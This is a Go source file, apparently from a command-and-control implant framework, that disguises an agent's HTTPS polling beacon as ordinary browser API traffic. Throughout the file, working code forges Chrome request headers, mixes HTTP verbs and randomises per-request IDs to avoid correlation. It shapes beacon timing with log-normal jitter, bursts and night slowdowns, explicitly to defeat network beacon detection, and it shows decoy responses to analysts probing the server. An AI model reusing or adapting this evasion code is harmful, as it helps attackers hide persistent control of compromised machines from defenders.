// REST-API mimicry for the HTTPS polling transport (blueprint Sprint 2.1,
// IOC-R10). The bare polling loop — a fixed verb to a fixed path on a fixed
// cadence — is a textbook beacon signature. This file makes the client look
// like a modern single-page-app's XHR/fetch traffic and gives the server a
// plausible face for anyone who probes the endpoint without a valid agent id:
//
//   - pollMethod:          weighted GET/POST/PUT verb mix (not always-GET/always-POST)
//   - applyBrowserHeaders: the coherent header set a Chrome fetch() call sends
//   - humanDelay:          bursty/idle/night jitter instead of a fixed period
//   - writeDecoyAPIResponse: a realistic empty paginated JSON for probes
//
// Endpoint rotation and long-poll live in polling.go; this file supplies the
// per-request/per-cadence camouflage those paths draw on.
package polling

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"math"
	"net/http"
	"strconv"
	"strings"
	"time"

	"internal/sync-mesh/pkg/transport"
)

// pollMethod picks the HTTP verb for a poll. A real REST client of an SPA mixes
// verbs; "GET whenever idle, POST whenever sending" is itself a beacon tell, so
// the fetch (no-result) path is spread across GET/POST/PUT ~70/25/5 and the
// submit path across POST/PUT ~80/20.
//
// Invariant: a poll that carries a command result MUST use a body-bearing verb
// (a GET query cannot carry the sealed result), so hasResult restricts the
// choice to POST/PUT. The caller places the agent id in the query for GET and
// in the JSON body for POST/PUT.
func pollMethod(hasResult bool) string {
	if hasResult {
		if cryptoRandN(5) == 0 { // 20% PUT, 80% POST
			return http.MethodPut
		}
		return http.MethodPost
	}
	switch n := cryptoRandN(20); {
	case n < 14: // 70%
		return http.MethodGet
	case n < 19: // 25%
		return http.MethodPost
	default: // 5%
		return http.MethodPut
	}
}

// applyBrowserHeaders sets the coherent header set a Chrome `fetch()`/XHR call
// carries, so the request blends with a page's own API traffic rather than
// reading as a bespoke Go client (blueprint IOC-R10/R11).
//
// Deliberately NOT set: Accept-Encoding. Chrome sends "gzip, deflate, br", but
// overriding it here disables the Go transport's transparent gzip handling and
// we'd have to decode br ourselves. The transport already advertises gzip and
// auto-decodes it, which is close enough and keeps the body path correct — noted
// as a documented, minor rest-gap rather than a silent wrong header.
// ua overrides the User-Agent (empty => the built-in Chrome UA); extra are
// malleable-profile headers merged LAST so an operator-supplied value wins over
// the mimicry default (ADV-6, evasion.NetworkConfig.Headers).
func applyBrowserHeaders(req *http.Request, ua string, extra map[string]string) {
	h := req.Header
	if h.Get("Accept") == "" {
		h.Set("Accept", "application/json, text/plain, */*")
	}
	h.Set("Accept-Language", "en-US,en;q=0.9")
	if ua == "" {
		ua = transport.ChromeUserAgent
	}
	h.Set("User-Agent", ua)
	// The sec-ch-ua* client hints are a Chromium-only signal — Firefox and Safari
	// do NOT send them. Emit them only for a Chromium-family UA so a profile that
	// mimics another browser does not manufacture an obvious UA/header tell.
	if isChromiumUA(ua) {
		h.Set("sec-ch-ua", `"Chromium";v="133", "Not(A:Brand";v="99", "Google Chrome";v="133"`)
		h.Set("sec-ch-ua-mobile", "?0")
		h.Set("sec-ch-ua-platform", `"Windows"`)
	}
	// XHR/fetch to a same-origin JSON API — the destination is "empty" (data),
	// the mode is cors, the site same-origin, exactly like an SPA's own calls.
	h.Set("Sec-Fetch-Site", "same-origin")
	h.Set("Sec-Fetch-Mode", "cors")
	h.Set("Sec-Fetch-Dest", "empty")
	// Profile-supplied headers win over the mimicry defaults (including UA).
	// Values go through expandHeaderValue so a header that MUST differ per
	// request can be expressed at all — see that function for why a fixed value
	// is the worse option.
	for k, v := range extra {
		h.Set(k, expandHeaderValue(v))
	}
}

// expandHeaderValue substitutes {{…}} placeholders in a profile header value,
// once per request.
//
// WHY THIS EXISTS. Several real products send a header whose value is different
// on every call: Microsoft Graph's optional `client-request-id` is a fresh GUID
// per request, and plenty of SDKs send a per-call trace id. A static header map
// cannot express that — and filling such a header with a FIXED value is worse
// than leaving it out: every beacon in the estate would then send the same GUID
// forever, which is a perfect correlator across hosts and across time. A missing
// optional header is unremarkable; a constant unique-looking one is a signature.
//
// Supported, deliberately few:
//
//	{{uuid}}    an RFC 4122 v4 UUID, lower-case
//	{{hex:N}}   N random hex characters (1..128)
//	{{ts}}      the current Unix time in milliseconds
//
// An UNKNOWN placeholder is left verbatim rather than blanked, so a typo shows
// up in the request instead of silently producing an empty header.
func expandHeaderValue(v string) string {
	if !strings.Contains(v, "{{") {
		return v
	}
	var sb strings.Builder
	for i := 0; i < len(v); {
		j := strings.Index(v[i:], "{{")
		if j < 0 {
			sb.WriteString(v[i:])
			break
		}
		sb.WriteString(v[i : i+j])
		rest := v[i+j:]
		k := strings.Index(rest, "}}")
		if k < 0 {
			// No closing braces: the rest is literal text.
			sb.WriteString(rest)
			break
		}
		token := strings.TrimSpace(rest[2:k])
		sb.WriteString(expandToken(token, rest[:k+2]))
		i += j + k + 2
	}
	return sb.String()
}

// expandToken resolves one placeholder. raw is the original "{{…}}" text, which
// is returned unchanged for anything unrecognised.
func expandToken(token, raw string) string {
	low := strings.ToLower(token)
	switch {
	case low == "uuid":
		return randomUUIDv4()
	case low == "ts":
		return strconv.FormatInt(time.Now().UnixMilli(), 10)
	case strings.HasPrefix(low, "hex:"):
		n, err := strconv.Atoi(strings.TrimSpace(low[4:]))
		if err != nil || n <= 0 {
			return raw
		}
		if n > 128 {
			n = 128
		}
		b := make([]byte, (n+1)/2)
		if _, err := rand.Read(b); err != nil {
			return raw
		}
		return hex.EncodeToString(b)[:n]
	}
	return raw
}

// randomUUIDv4 builds a version-4 UUID from crypto/rand. Hand-rolled because
// the module vendors no UUID package and this is the only consumer.
func randomUUIDv4() string {
	var b [16]byte
	if _, err := rand.Read(b[:]); err != nil {
		// A UUID that is not random is worse than none; fall back to a
		// timestamp-derived value that is at least not a constant.
		ts := uint64(time.Now().UnixNano())
		for i := 0; i < 8; i++ {
			b[i] = byte(ts >> (8 * i))
			b[i+8] = byte(ts>>(8*i)) ^ 0x5a
		}
	}
	b[6] = (b[6] & 0x0f) | 0x40 // version 4
	b[8] = (b[8] & 0x3f) | 0x80 // variant RFC 4122
	return fmt.Sprintf("%x-%x-%x-%x-%x", b[0:4], b[4:6], b[6:8], b[8:10], b[10:16])
}

// isChromiumUA reports whether a User-Agent is Chromium-family (Chrome/Edge),
// which is what may legitimately send sec-ch-ua client hints.
func isChromiumUA(ua string) bool {
	l := strings.ToLower(ua)
	return strings.Contains(l, "chrome") || strings.Contains(l, "chromium") || strings.Contains(l, "edg/")
}

// Human-jitter shaping constants (blueprint Sprint 2.x). humanDelay draws its
// multiplier from a LOG-NORMAL distribution — the empirically observed shape of
// real browser HTTP request timing (Paxson & Floyd 1995; Mah 1997; later Chrome
// traffic studies): a mass of short gaps (a burst of clicks) with a HEAVY TAIL
// of long ones (the user reads, steps away, takes a call). This defeats the
// statistical beacon tests advanced NDR/NTA runs on inter-arrival times —
// Kolmogorov–Smirnov, interval entropy, autocorrelation, heavy-tail — that
// trivially catch UNIFORM jitter (too flat) and the old BI-MODAL jitter (two
// sharp peaks at base and 2–5× base that a KS-test rejects on sight).
const (
	// defaultHumanSigma is the log-normal σ. 0.4 is too tight (reads uniform),
	// 1.0 has too many extreme outliers (operationally slow); 0.6 matches
	// measured Chrome browsing.
	defaultHumanSigma = 0.6
	// defaultHumanMaxMul hard-caps the multiplier so a tail draw can never blow
	// the delay out to an absurd length.
	defaultHumanMaxMul = 15.0

	// Cadence multipliers for the non-work windows. Work/office hours run at the
	// drawn rate (×1); these scale it up outside them.
	sleepScale    = 2.0 // deep sleep window: browsers go quiet overnight
	shoulderScale = 1.5 // the ramp hours between sleep and work
)

// HumanSchedule describes the local hour-of-day windows that scale the beacon
// cadence: inside WORK/office hours the cadence runs at the log-normal rate,
// during the SLEEP window it is slowed (people and their browsers go quiet
// overnight), and the shoulder hours in between sit at an intermediate rate.
// Hours are [start,end) on a local 0–23 clock and MAY wrap past midnight (e.g.
// sleep 22→6). A window whose Start == End is treated as UNSET/disabled.
type HumanSchedule struct {
	WorkStart, WorkEnd   int
	SleepStart, SleepEnd int
}

// DefaultHumanSchedule reproduces the framework's original hardcoded behaviour:
// 08–20 office hours (×1), 22–06 sleep (×2), and the 06–08 / 20–22 shoulders
// (×1.5). NewClient applies this when a caller leaves ClientConfig.Schedule as
// its zero value, so the night-slowdown stays on by default.
func DefaultHumanSchedule() HumanSchedule {
	return HumanSchedule{WorkStart: 8, WorkEnd: 20, SleepStart: 22, SleepEnd: 6}
}

// scale returns the cadence multiplier for a local hour under this schedule.
// Sleep wins over work if the (mis-)configured windows overlap. When NEITHER
// window is set the schedule is disabled and every hour runs at ×1.
func (s HumanSchedule) scale(hour int) float64 {
	if s.SleepStart != s.SleepEnd && inWindow(hour, s.SleepStart, s.SleepEnd) {
		return sleepScale
	}
	if s.WorkStart != s.WorkEnd && inWindow(hour, s.WorkStart, s.WorkEnd) {
		return 1.0
	}
	if s.WorkStart == s.WorkEnd && s.SleepStart == s.SleepEnd {
		return 1.0 // schedule disabled
	}
	return shoulderScale
}

// inWindow reports whether hour ∈ [start,end) on a 24h clock, handling windows
// that wrap past midnight (start > end, e.g. 22→6).
func inWindow(hour, start, end int) bool {
	if start <= end {
		return hour >= start && hour < end
	}
	return hour >= start || hour < end
}

// humanDelay shapes base into a log-normal-distributed, schedule-scaled delay.
// The multiplier m = exp(σ·Z), Z ~ N(0,1) sourced from crypto/rand (Box–Muller,
// no math/rand seed to leak), is clamped to [1, maxMul] so the result is never
// faster than base and never absurdly long; the schedule then scales it for the
// local hour. Output is always ≥ base.
//
// The [1, maxMul] floor deliberately folds the lower half of the log-normal onto
// base (a point mass at the configured floor) — callers rely on never beaconing
// faster than configured. The upper half keeps the natural heavy tail.
//
// sigma <= 0 uses defaultHumanSigma; maxMul < 1 uses defaultHumanMaxMul. hour is
// the local hour-of-day (0–23); callers pass time.Now().Hour() in production and
// a fixed value in tests for determinism.
func humanDelay(base time.Duration, hour int, sigma, maxMul float64, sched HumanSchedule) time.Duration {
	if base <= 0 {
		return base
	}
	if sigma <= 0 {
		sigma = defaultHumanSigma
	}
	if maxMul < 1 {
		maxMul = defaultHumanMaxMul
	}
	// Log-normal multiplier centred at 1.0 (μ = 0 in log-space): exp(σ·Z).
	m := math.Exp(sigma * cryptoNormalSample())
	if m < 1 {
		m = 1
	}
	if m > maxMul {
		m = maxMul
	}
	d := time.Duration(float64(base) * m)
	// Schedule scaling preserves the distribution shape, shifts the scale later.
	if f := sched.scale(hour); f > 1 {
		d = time.Duration(float64(d) * f)
	}
	if d < base {
		d = base
	}
	return d
}

// burstState is the burst simulator's mode.
type burstState int

const (
	burstIdle burstState = iota
	burstActive
)

// HumanTimer produces successive inter-poll delays that follow the log-normal
// human model (humanDelay) and, when Burst is enabled, occasionally enters a
// short BURST of rapid polls — modelling "user opens five tabs, then reads for
// three minutes". Real browsing has both a heavy tail AND bursts; a pure
// per-sample distribution has no bursts, which burst-detection heuristics look
// for.
//
// NOT safe for concurrent use: the polling client owns one and calls Next from
// its single poll loop.
type HumanTimer struct {
	sigma  float64
	maxMul float64
	sched  HumanSchedule
	burst  bool

	state     burstState
	burstLeft int // remaining rapid polls in the active burst
}

// NewHumanTimer builds a timer. sigma/maxMul <= 0 fall back to the defaults;
// a zero-value sched disables schedule scaling (callers that want the default
// night-slowdown pass DefaultHumanSchedule()).
func NewHumanTimer(sigma, maxMul float64, sched HumanSchedule, burst bool) *HumanTimer {
	return &HumanTimer{sigma: sigma, maxMul: maxMul, sched: sched, burst: burst}
}

// Next returns the delay before the next poll for a drawn base interval. hour is
// the local hour-of-day. When burst mode is off it is exactly the log-normal
// humanDelay. When on, ~1-in-12 idle polls opens a burst of 3–8 rapid polls
// (200ms–3s, ignoring base — bursts run BELOW the fence floor by design) before
// returning to the log-normal cadence.
func (h *HumanTimer) Next(base time.Duration, hour int) time.Duration {
	if h.burst {
		switch h.state {
		case burstActive:
			h.burstLeft--
			if h.burstLeft <= 0 {
				h.state = burstIdle
			}
			return cryptoRandDuration(500*time.Millisecond, 3*time.Second)
		default: // burstIdle
			if cryptoRandN(12) == 0 { // ~8% chance to open a burst
				h.state = burstActive
				h.burstLeft = 2 + cryptoRandN(6) // this poll + 2..7 more = 3..8 total
				return cryptoRandDuration(200*time.Millisecond, time.Second)
			}
		}
	}
	return humanDelay(base, hour, h.sigma, h.maxMul, h.sched)
}

// decoyBody is a realistic empty paginated API response served to callers that
// hit the endpoint without a valid agent id — a scanner or curious analyst sees
// a boring, well-formed JSON list API, not a 404 or an obviously-custom shape.
const decoyBody = `{"data":[],"page":1,"per_page":50,"total":0,"has_more":false}`

// writeDecoyAPIResponse writes the decoy list response with a 200 status.
func writeDecoyAPIResponse(w http.ResponseWriter) {
	w.Header().Set("Content-Type", "application/json")
	w.Header().Set("Cache-Control", "no-store")
	w.WriteHeader(http.StatusOK)
	w.Write([]byte(decoyBody))
}
